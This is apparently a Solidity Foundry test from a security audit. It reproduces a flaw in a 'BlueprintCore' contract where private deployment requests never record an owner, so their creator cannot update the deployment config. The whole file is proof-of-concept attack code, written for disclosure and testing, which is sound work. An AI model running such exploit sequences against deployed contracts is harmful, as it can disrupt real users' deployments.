// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // Before probe: a legitimate user creates an agent, worker picks it up, user updates config.
        address user = address(0xB0B);
        bytes32 pid1 = bytes32(uint256(1));
        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithToken(
            pid1, "proposal", address(0), "url", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid1, req1);

        bytes memory data1 = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfig,
            (address(mockToken), pid1, req1, "config1")
        );
        vm.prank(user);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker creates a private deployment request. deploymentOwners[req2] is never set.
        bytes32 pid2 = bytes32(uint256(2));
        vm.prank(attacker);
        bytes32 req2 = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid2, "proposal2", workerAddress, "url2"
        );

        // After probe: the request creator cannot update their own deployment config.
        bytes memory data2 = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfig,
            (address(mockToken), pid2, req2, "config2")
        );
        vm.prank(attacker);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "after probe should fail");
    }
}
